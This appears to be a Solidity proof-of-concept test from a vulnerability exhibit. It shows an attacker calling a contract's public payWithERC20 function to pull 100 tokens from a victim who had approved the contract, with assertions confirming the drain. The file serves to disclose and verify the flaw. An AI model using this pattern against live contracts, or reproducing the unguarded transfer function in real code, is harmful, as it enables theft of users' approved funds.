// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_9108_L09b1b2_r4 is ExhibitHarness {
    address constant FEE_WALLET = address(0x7D8be0Dd8915E3511fFDDABDD631812be824f578);

    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("attacker_gain", 100e18);

        address attacker = address(0xBAD);
        address victim = address(0xCAFE);
        _attacker(attacker);
        _victim(victim);
        _protocol(FEE_WALLET);

        // Normal owner configuration: add standard payment token and cost
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), 100e18);

        // Victim funds and approves blueprint for normal agent creation
        mockToken.mint(victim, 1000e18);
        vm.prank(victim);
        mockToken.approve(address(blueprint), type(uint256).max);

        // Attacker abuses public payWithERC20 to pull victim's approved tokens
        vm.prank(attacker);
        blueprint.payWithERC20(address(mockToken), 100e18, victim, attacker);

        assertEq(mockToken.balanceOf(attacker), 100e18, "attacker did not steal");
        assertEq(mockToken.balanceOf(victim), 900e18, "victim not drained");
    }
}
